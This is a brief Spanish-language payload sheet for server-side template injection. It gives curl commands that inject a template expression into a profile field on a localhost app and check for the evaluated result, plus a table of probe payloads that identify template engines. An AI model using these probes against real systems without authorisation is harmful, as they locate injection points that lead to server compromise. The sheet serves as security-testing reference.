# Payloads — ssti

```bash
BASE=http://localhost:3000
curl -s -o /dev/null "$BASE/profile" -H "Cookie: token=$TA" --data-urlencode 'username=#{1337*3}'
curl -s "$BASE/profile" -H "Cookie: token=$TA" | grep -o 4011
```
**Éxito:** aparece `4011` y no `#{1337*3}`. Restaura el nombre al terminar.

## Identificar el motor
| Payload | Resultado | Motor probable |
|---|---|---|
| `#{7*7}` | `49` | Pug, Ruby ERB interpolado |
| `{{7*7}}` | `49` | Jinja2, Twig, Nunjucks |
| `{{7*'7'}}` | `7777777` / `49` | Jinja2 / Twig |
| `${7*7}` | `49` | Freemarker, Velocity, EL |
| `<%= 7*7 %>` | `49` | ERB, EJS |

Fuentes: PortSwigger SSTI, PayloadsAllTheThings (Server Side Template Injection).
